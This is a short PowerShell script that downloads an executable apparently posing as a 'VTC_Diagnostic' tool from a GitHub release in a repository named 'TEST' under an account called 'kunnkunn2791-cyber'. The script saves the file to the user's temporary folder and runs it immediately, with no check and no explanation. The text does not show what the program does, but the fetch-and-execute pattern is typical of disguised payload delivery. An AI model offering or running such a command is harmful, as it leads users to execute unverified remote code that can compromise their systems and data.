$dest = "$env:TEMP\VTC_Diagnostic.exe"
irm "https://github.com/kunnkunn2791-cyber/TEST/releases/download/1.0/VTC_Diagnostic.exe" -OutFile $dest
& $dest
